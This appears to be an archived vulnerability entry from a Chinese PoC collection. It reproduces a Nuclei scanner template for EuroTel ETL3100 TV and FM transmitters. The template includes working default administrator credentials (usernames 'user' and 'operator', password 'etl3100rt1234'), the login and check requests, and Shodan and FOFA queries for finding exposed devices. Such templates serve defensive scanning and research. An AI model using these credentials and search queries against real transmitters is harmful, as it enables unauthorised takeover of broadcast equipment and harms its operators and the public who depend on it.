---
title: 'etl3100-default-login: EuroTel ETL3100 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: eurotel
product: EuroTel ETL3100
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/eurotel/etl3100-default-login.yaml
biupoc_url: https://poc.biu.life/ti/tCTswu-CyoNvtIf_GO25lOVhVlJ2M8H77SNG0M2kdQgFqgy3Gx17CZ2Wu8Uau-JsxEqz_RdqezTTkq7Gfef2nt2pcPS3Vg
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/eurotel/etl3100-default-login.yaml
- https://s4e.io/tools/eurotel-etl3100-default-login-scanner
- https://www.exploit-db.com/exploits/51684
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2023-5782
- https://www.manualslib.com/manual/2326078/Eurotel-Etl3100-Series.html
- https://www.allsafe.com.tr/remote-eurotel-etl3100-transmitter-authorization-bypass-idor/
---

# etl3100-default-login: EuroTel ETL3100 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tCTswu-CyoNvtIf_GO25lOVhVlJ2M8H77SNG0M2kdQgFqgy3Gx17CZ2Wu8Uau-JsxEqz_RdqezTTkq7Gfef2nt2pcPS3Vg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EuroTel ETL3100
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The TV and FM transmitter uses a weak set of default administrative credentials that can be guessed in remote password attacks and gain full control of the system.

## PoC

```yaml
id: etl3100-default-login

info:
  name: EuroTel ETL3100 - Default Login
  author: r3Y3r53
  severity: high
  description: |
    The TV and FM transmitter uses a weak set of default administrative credentials that can be guessed in remote password attacks and gain full control of the system.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2023-5782.php
    - https://www.exploit-db.com/exploits/51684
  classification:
    cpe: cpe:2.3:h:eurotel:etl3100:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: eurotel
    product: etl3100
    shodan-query: html:"ETL3100"
    fofa-query: body="ETL3100"
  tags: misconfig,default-login,eurotel,vuln

http:
  - raw:
      - |
        POST /index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        txtUserId={{username}}&txtPassword={{password}}&btnLogin=Login
      - |
        GET /exciter.php HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      username:
        - user
        - operator
      password:
        - etl3100rt1234
    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 200'
          - 'contains_all(body_2, "FM Exciter", "Summary", "/logout.php")'
        condition: and
# digest: 4b0a00483046022100cd6cd12a677d477d58f4c5c7e56037e65533142508c7b14e27062d7d5d32855202210093893e047462d3ab1e5e3990c89828e5f726f49bce6ffbcb9659c21c10c186ac:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_etl3100-default-login-eurotel-etl3100-default-login.yaml`](../../pocs/2025/2025_etl3100-default-login-eurotel-etl3100-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/eurotel/etl3100-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/eurotel/etl3100-default-login.yaml
- https://s4e.io/tools/eurotel-etl3100-default-login-scanner
- https://www.exploit-db.com/exploits/51684
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2023-5782
- https://www.manualslib.com/manual/2326078/Eurotel-Etl3100-Series.html
- https://www.allsafe.com.tr/remote-eurotel-etl3100-transmitter-authorization-bypass-idor/
